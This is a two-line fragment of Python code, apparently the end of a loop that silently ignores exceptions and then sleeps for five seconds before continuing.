            except: pass
            time.sleep(5)
